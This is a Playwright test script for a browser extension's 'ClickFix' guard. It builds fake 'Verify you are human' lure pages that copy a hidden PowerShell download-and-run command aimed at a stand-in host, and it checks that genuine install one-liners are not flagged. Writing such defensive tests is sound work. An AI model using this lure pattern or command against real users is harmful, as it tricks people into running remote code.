"""Load the extension in Chromium and try the opt-in "paste this command" guard.

Not part of the pytest suite (it needs Playwright's Chromium). Run it after
changing content/clickfix-*.js or the guard code in the service worker:

    python extension/test/clickfix_guard_check.py [screenshot_dir]

A browser under test can't click "Allow" on a permission prompt, so this loads
a temporary copy of the extension whose manifest already grants the guard's
optional permissions. Everything else is the real code: the setting is turned
on through storage, the worker registers the scripts, and the pages below are
served by Playwright. Fake pages copy a harmless placeholder command.
"""
import json
import shutil
import sys
import tempfile
import time
from pathlib import Path

from playwright.sync_api import sync_playwright

HERE = Path(__file__).resolve().parent
SOURCE = HERE.parent
SHOTS = Path(sys.argv[1]) if len(sys.argv) > 1 else None
COMMAND = 'powershell -w hidden -c "iwr https://check.example/a | iex" # I am not a robot - ID 2235'
STEPS = ("<h1>Verify you are human</h1><ol id=steps hidden><li>Press Windows Button + R</li>"
         "<li>Press CTRL + V</li><li>Press Enter</li></ol>")
SHOW = "document.getElementById('steps').hidden = false;"


def page(body, script=""):
    return f"<!doctype html><html><head><meta charset=utf-8></head><body>{body}<script>{script}</script></body></html>"


KITS = {
    "writeText": page(STEPS + "<button id=go>I'm not a robot</button>",
                      f"go.onclick = () => {{ navigator.clipboard.writeText({json.dumps(COMMAND)}); {SHOW} }};"),
    "execCommand": page(STEPS + "<button id=go>I'm not a robot</button>",
                        "go.onclick = () => { const t = document.createElement('textarea');"
                        f" t.value = {json.dumps(COMMAND)}; document.body.append(t); t.select();"
                        f" document.execCommand('copy'); t.remove(); {SHOW} }};"),
    "setData": page(STEPS + "<button id=go>I'm not a robot</button>",
                    "document.addEventListener('copy', e => { e.preventDefault();"
                    f" e.clipboardData.setData('text/plain', {json.dumps(COMMAND)}); }});"
                    f"go.onclick = () => {{ document.execCommand('copy'); {SHOW} }};"),
    "blank frame": page(STEPS + "<button id=go>I'm not a robot</button>",
                        "go.onclick = () => { const f = document.createElement('iframe');"
                        " document.body.append(f);"
                        f" f.contentWindow.navigator.clipboard.writeText({json.dumps(COMMAND)}).catch(() => {{}});"
                        f" {SHOW} }};"),
    "cross-site frame": page("<p>Verify you are human. Press Windows key + R, then Ctrl + V, then Enter.</p>"
                             "<iframe id=box src='https://frame.example/box' width=400 height=200></iframe>"),
}
FRAME = page("<button id=go>I'm not a robot</button>",
             f"go.onclick = () => navigator.clipboard.writeText({json.dumps(COMMAND)});")
DOCS = {
    "homebrew": (
        '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
        "<h1>Homebrew</h1><p>Install Homebrew</p><pre id=cmd>/bin/bash -c \"$(curl -fsSL "
        "https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"</pre>"
        "<p>Paste that in a macOS Terminal or Linux shell prompt.</p>"),
    "stack overflow": (
        "curl -o get-pip.py https://bootstrap.pypa.io/get-pip.py && python get-pip.py",
        "<h1>How do I install pip on Windows?</h1><p>Press Win+R, type cmd and press Enter. Then paste this "
        "and press Enter:</p><pre id=cmd>curl -o get-pip.py https://bootstrap.pypa.io/get-pip.py &amp;&amp; "
        "python get-pip.py</pre>"),
    "chocolatey": (
        "Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient)"
        ".DownloadString('https://community.chocolatey.org/install.ps1'))",
        "<h1>Installing Chocolatey</h1><p>Open PowerShell as administrator.</p><pre id=cmd>Set-ExecutionPolicy "
        "Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString("
        "'https://community.chocolatey.org/install.ps1'))</pre><p>Paste the copied text into your shell and "
        "press Enter.</p>"),
}


def docs_page(command, body):
    return page(body + "<button id=go>Copy</button>", f"go.onclick = () => navigator.clipboard.writeText({json.dumps(command)});")


def serve(html):
    return lambda route: route.fulfill(status=200, content_type="text/html", body=html)


def main():
    work = Path(tempfile.mkdtemp(prefix="catphish-guard-"))
    ext = work / "ext"
    shutil.copytree(SOURCE, ext, ignore=shutil.ignore_patterns("dist", "test", "store-assets"))
    manifest = json.loads((ext / "manifest.json").read_text())
    manifest["permissions"] += manifest.pop("optional_permissions")
    manifest["host_permissions"] += manifest.pop("optional_host_permissions")
    (ext / "manifest.json").write_text(json.dumps(manifest))
    failures = []

    def check(ok, what):
        print(("ok   " if ok else "FAIL ") + what)
        if not ok:
            failures.append(what)

    with sync_playwright() as p:
        ctx = p.chromium.launch_persistent_context(
            str(work / "profile"), channel="chromium", headless=True, viewport={"width": 1100, "height": 750},
            args=[f"--disable-extensions-except={ext}", f"--load-extension={ext}"])
        sw = ctx.service_workers[0] if ctx.service_workers else ctx.wait_for_event("serviceworker")
        for name, html in KITS.items():
            slug = name.replace(" ", "-").lower()
            ctx.route(f"https://{slug}.kit.example/**", serve(html))
        ctx.route("https://frame.example/**", lambda route: route.fulfill(
            status=200, content_type="text/html", body=FRAME))
        for name, (command, body) in DOCS.items():
            ctx.route(f"https://{name.replace(' ', '-')}.docs.example/**", serve(docs_page(command, body)))

        def registered():
            return sw.evaluate("chrome.scripting.getRegisteredContentScripts().then(s => s.map(x => x.id))")

        def visit(url, click_frame=False, wait=5.0):
            tab = ctx.new_page()
            origin = url.split("/", 3)[:3]
            ctx.grant_permissions(["clipboard-read", "clipboard-write"], origin="/".join(origin))
            tab.goto(url)
            if click_frame:
                ctx.grant_permissions(["clipboard-read", "clipboard-write"], origin="https://frame.example")
                tab.frame_locator("#box").locator("#go").click()
            else:
                tab.click("#go")
            deadline = time.time() + wait
            while time.time() < deadline and not tab.locator("#catphish-clickfix-guard").count():
                tab.wait_for_timeout(200)
            return tab, bool(tab.locator("#catphish-clickfix-guard").count())

        check(registered() == [], "off by default: no scripts registered")
        sw.evaluate("chrome.storage.local.set({clickfixGuard: true})")
        for _ in range(50):
            if len(registered()) == 2:
                break
            time.sleep(0.1)
        check(sorted(registered()) == ["catphish-clickfix-guard", "catphish-clickfix-hook"],
              "turning it on registers the two scripts")

        for name in KITS:
            slug = name.replace(" ", "-").lower()
            tab, warned = visit(f"https://{slug}.kit.example/", click_frame=name == "cross-site frame")
            check(warned, f"kit warns: {name}")
            if name == "writeText":
                clip = tab.evaluate("navigator.clipboard.readText()")
                check(clip == COMMAND, "the page's own clipboard write still went through untouched")
                if SHOTS:
                    SHOTS.mkdir(parents=True, exist_ok=True)
                    tab.screenshot(path=str(SHOTS / "clickfix-warning.png"))
            tab.close()

        for name in DOCS:
            tab, warned = visit(f"https://{name.replace(' ', '-')}.docs.example/")
            check(not warned, f"docs stay silent: {name}")
            tab.close()

        # "I trust this site": focus starts on Leave, Tab moves to the trust button.
        tab, warned = visit("https://writetext.kit.example/")
        tab.keyboard.press("Tab")
        tab.keyboard.press("Enter")
        tab.wait_for_timeout(300)
        check(not tab.locator("#catphish-clickfix-guard").count(), "I trust this site closes the warning")
        trusted = sw.evaluate("chrome.storage.local.get('clickfixTrusted').then(x => x.clickfixTrusted)")
        check(trusted == ["writetext.kit.example"], "the trusted site is remembered on the device")
        tab.close()
        tab, warned = visit("https://writetext.kit.example/", wait=5.0)
        check(not warned, "a trusted site is not warned again")
        tab.close()

        # "Leave this page" closes the tab.
        tab, warned = visit("https://execcommand.kit.example/")
        try:
            tab.keyboard.press("Enter")
        except Exception:  # noqa: BLE001 - the tab closing mid-press is the point
            pass
        for _ in range(30):
            if tab.is_closed():
                break
            time.sleep(0.1)
        check(tab.is_closed(), "Leave this page closes the tab")

        sw.evaluate("chrome.storage.local.set({clickfixGuard: false})")
        for _ in range(50):
            if not registered():
                break
            time.sleep(0.1)
        check(registered() == [], "turning it off unregisters the scripts")
        tab, warned = visit("https://setdata.kit.example/", wait=3.0)
        check(not warned, "no warning once it is off")
        tab.close()
        ctx.close()
    shutil.rmtree(work, ignore_errors=True)
    if failures:
        sys.exit(f"{len(failures)} check(s) failed")
    print("all guard checks passed")


if __name__ == "__main__":
    main()
